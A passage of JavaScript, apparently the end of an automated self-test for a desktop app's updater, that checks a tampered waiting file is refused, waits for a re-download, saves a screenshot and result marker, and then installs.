  ok = out(/apply failed: the waiting file was changed/.test(log), "a file changed while it waited is refused | " + JSON.stringify(st())) && ok;
  await until(() => !["checking", "downloading"].includes(st().phase), 120000); if (st().phase !== "ready") await press("appcheck"); await until(() => st().phase === "ready", 120000); await wait(500);
  try { fs.writeFileSync(process.env.VF_SELFTEST + ".png", (await wc.capturePage()).toPNG()); } catch (_) {}
  ok = out(st().phase === "ready" && await card(), "downloaded again, intact") && ok; fs.writeFileSync(process.env.VF_SELFTEST + ".done", ok ? "ok" : "bad"); if (ok) await press("appinstall"); else app.exit(1);
}
